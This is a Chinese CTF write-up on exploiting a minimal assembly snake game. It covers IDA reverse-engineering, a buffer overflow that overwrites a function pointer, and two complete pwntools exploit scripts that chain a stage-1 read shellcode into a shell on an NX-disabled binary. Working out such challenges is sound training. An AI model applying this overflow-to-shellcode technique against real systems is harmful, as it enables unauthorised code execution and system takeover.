
# 目录

- [先看程序基本信息](#%E5%85%88%E7%9C%8B%E7%A8%8B%E5%BA%8F%E5%9F%BA%E6%9C%AC%E4%BF%A1%E6%81%AF)
- [IDA逆向](#IDA%E9%80%86%E5%90%91)
- [攻击脚本编写](#%E6%94%BB%E5%87%BB%E8%84%9A%E6%9C%AC%E7%BC%96%E5%86%99)
- [exp](#exp)



题目描述：

> 这是某位学长在学习汇编语言这门课的一个小作业，他在研究怎么尽可能的写出一个足够小的贪吃蛇，游戏本身完全可玩，也并没有什么死亡后或者通关后冒出来排名或者输入名字的老掉牙套路，关注游戏的每一帧吧。

# 先看程序基本信息

![Pasted image 20261129135203.png](<../content/binary/question ctf 2026/img/Pasted image 20261129135203.png>)

- 64位 ELF，可执行，静态链接，保护全关

![Pasted image 20261129135300.png](<../content/binary/question ctf 2026/img/Pasted image 20261129135300.png>)

- 运行发现是一个简易的命令行小游戏贪吃蛇


# IDA逆向

![Pasted image 20261129150304.png](<../content/binary/question ctf 2026/img/Pasted image 20261129150304.png>)

- 这里可以发现程序的主循环，先是读取我们的操作，然后通过函数指针调用移动函数，接着再进行绘制

![Pasted image 20261129150408.png](<../content/binary/question ctf 2026/img/Pasted image 20261129150408.png>)

![Pasted image 20261129150651.png](<../content/binary/question ctf 2026/img/Pasted image 20261129150651.png>)

通过这里的read函数的第二个参数，可以找到用户输入的部分

![Pasted image 20261129150730.png](<../content/binary/question ctf 2026/img/Pasted image 20261129150730.png>)

可以发现这里离我们的函数指针很近，大概率的思路是利用输入的栈溢出来覆盖我们的函数指针，先看看这里read函数的count是多少，这里count的计算依赖几个寄存器：

```python
mov     edx, r8d
.text:00000000004001B2                 sub     edx, offset byte_4004A0
.text:00000000004001B8                 dec     edx             ; count
```

所以 `count` = r8d - 0x4004a0 - 1

![Pasted image 20261129151449.png](<../content/binary/question ctf 2026/img/Pasted image 20261129151449.png>)

- 经过调试，能输入 0x17 也就是 23 位 的字节，完全可以覆盖函数指针！

# 攻击脚本编写

由于 NX 没开启，

![Pasted image 20261129152803.png](<../content/binary/question ctf 2026/img/Pasted image 20261129152803.png>)

并且整个空间都是 rwxp 的

我们可以写 shellcode 在 bss 上，然后修改 0x4004a8 值使其跳转到我们的shellcode的其实位置去执行，但是由于我们能输入的数据很少，所以得先自己构造一个 read函数，使其具有充足的count供以我们输入提权shellcode，

![Pasted image 20261129152656.png](<../content/binary/question ctf 2026/img/Pasted image 20261129152656.png>)

这里能发现，开始调用 0x4004a8 时我们的rsi的值还是没变，所以我们能用很短的shellcode来构造 read

```python
payload=b'x'+stage1 # length: 7
payload+=b'\x90'
payload+=p64(0x4004a1)  # 修改 0x4004a8, 调用我们的shellcode
payload += b'\x90' * 7    # 填满 23 字节，防止缓冲区有残留数据干扰后续攻击
p.send(payload)
```

![Pasted image 20261129153731.png](<../content/binary/question ctf 2026/img/Pasted image 20261129153731.png>)

![Pasted image 20261129153801.png](<../content/binary/question ctf 2026/img/Pasted image 20261129153801.png>)

成功修改，

![Pasted image 20261129153824.png](<../content/binary/question ctf 2026/img/Pasted image 20261129153824.png>)

成功执行大输入read

这时候我们就可以输入我们的shellcode了，先填充到 0x4004a8，然后在这里写上我们的shellcode

![Pasted image 20261129161548.png](<../content/binary/question ctf 2026/img/Pasted image 20261129161548.png>)

# exp

```python
from pwn import *

context.terminal = ['tmux', 'new-window']
context.arch = 'amd64'

p=process(b'./snake')

stage1=asm("""
xor eax, eax
mov dl, 0xff
syscall
""")

gdb.attach(p, 'b *0x4000c7')
payload=b'x'+stage1 # length: 7
payload+=b'\x90'
payload+=p64(0x4004a1)  # 修改 0x4004a8, 调用我们的shellcode
payload += b'\x90' * 7
p.send(payload)

shellcode=shellcraft.sh()
payload2=b'A'*7+b'\x90'  # 因为我们的写入是从0x4004a0开始写的
payload2+=asm(shellcode)

p.send(payload2)

p.interactive()
```

![Pasted image 20261129161316.png](<../content/binary/question ctf 2026/img/Pasted image 20261129161316.png>)

但是打远程的时候，发现不能成功getshell，后来没开gdb，直接打本地的时候，发现也是 BrokenPipe了！！，感觉可能构造破坏了栈，但是调试下来并没有什么破坏的地方啊

上网了解到一种叫做时序和缓存的东西，因为直接运行程序时，程序跑太快了，而我们是连续发了两次payload，这两次发送可能会因为时序问题导致程序读取错位，所以我们只使用一次send即能避免这种错误

```python
from pwn import *

context.terminal = ['tmux', 'new-window']
context.arch = 'amd64'

p=process(b'./snake')
# p=remote('nc1.ctfplus.cn',22615)

stage1=asm("""
xor eax, eax
mov dl, 0xff
syscall
""")

# gdb.attach(p, 'b *0x4000c7')
payload=b'x'+stage1 # length: 7
payload+=b'\x90'
payload+=p64(0x4004a1)  # 修改 0x4004a8, 调用我们的shellcode
payload += b'\x90' * 7

shellcode=shellcraft.sh()
payload2=b'A'*7+b'\x90'  # 因为我们的写入是从0x4004a0开始写的
payload2+=asm(shellcode)

p.send(payload+payload2)

p.interactive()
```

远程靶机：

![Pasted image 20261129163050.png](<../content/binary/question ctf 2026/img/Pasted image 20261129163050.png>)